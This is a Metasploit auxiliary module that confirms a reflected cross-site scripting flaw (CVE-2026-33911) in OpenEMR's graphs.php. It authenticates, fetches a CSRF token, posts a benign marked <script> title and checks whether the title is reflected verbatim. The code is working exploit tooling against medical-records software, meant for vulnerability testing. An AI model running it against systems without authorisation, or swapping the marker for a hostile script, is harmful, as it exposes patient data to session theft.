##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 graphs.php Reflected XSS (title)',
        'Description' => %q{
          Reflected cross-site scripting (CWE-79) in library/ajax/graphs.php in OpenEMR prior to
          8.0.0.3. The POST title is placed into $graph_build['title'] and emitted with
          json_encode(..., JSON_UNESCAPED_SLASHES) WITHOUT JSON_HEX_TAG and without an
          application/json Content-Type (so the response is text/html). A <script> payload in
          title is therefore reflected verbatim in a text/html response whenever the graph
          renders (requires the patients/med ACL and >= 2 data points for the chosen series).
          This module confirms the flaw read-only: it POSTs a marked benign <script> title and
          verifies the payload is reflected verbatim in a non-JSON response. Nothing is stored.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33911']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'A clinical OpenEMR user (patients/med ACL)', 'admin']),
        OptString.new('PASSWORD', [true, 'The OpenEMR password', '']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default']),
        OptString.new('PID', [true, 'Patient id with >= 2 vitals data points', '1001']),
        OptString.new('SERIES', [true, 'form_vitals column to graph', 'pulse'])
      ]
    )
  end

  MARKER = '<script>AMNDR33911XSS()</script>'.freeze

  def run
    cookie = do_login
    return if cookie.nil?

    token = get_csrf(cookie)
    if token.to_s.empty?
      print_error('Could not obtain csrf_token_form')
      return
    end

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'library', 'ajax', 'graphs.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'], 'pid' => datastore['PID'] },
      'vars_post' => { 'csrf_token_form' => token, 'table' => 'form_vitals',
                       'name' => datastore['SERIES'], 'title' => MARKER }
    )
    unless res
      print_error('No response from graphs.php')
      return
    end

    ct = res.headers['Content-Type'].to_s
    raw = res.body.to_s.include?(MARKER)
    non_json = !ct.downcase.include?('application/json')

    print_status("POST graphs.php?pid=#{datastore['PID']} name=#{datastore['SERIES']} -> HTTP #{res.code}, content-type=#{ct.inspect}")
    print_status("raw <script> reflected verbatim=#{raw}, served_as_non_json=#{non_json}")

    if raw && non_json
      print_good('CVE-2026-33911 confirmed - title reflected verbatim as <script> in a text/html ' \
                 'response (json_encode without JSON_HEX_TAG, no JSON content-type). Reflected XSS.')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'graphs.php title reflected XSS')
    else
      print_error('Not confirmed (no verbatim reflection, or served as JSON, or graph had < 2 data points)')
    end
  end

  def get_csrf(cookie)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return '' unless res

    body = res.body.to_s
    if (m = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i))
      return m[1]
    end
    if (m = body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i))
      return m[1]
    end

    ''
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
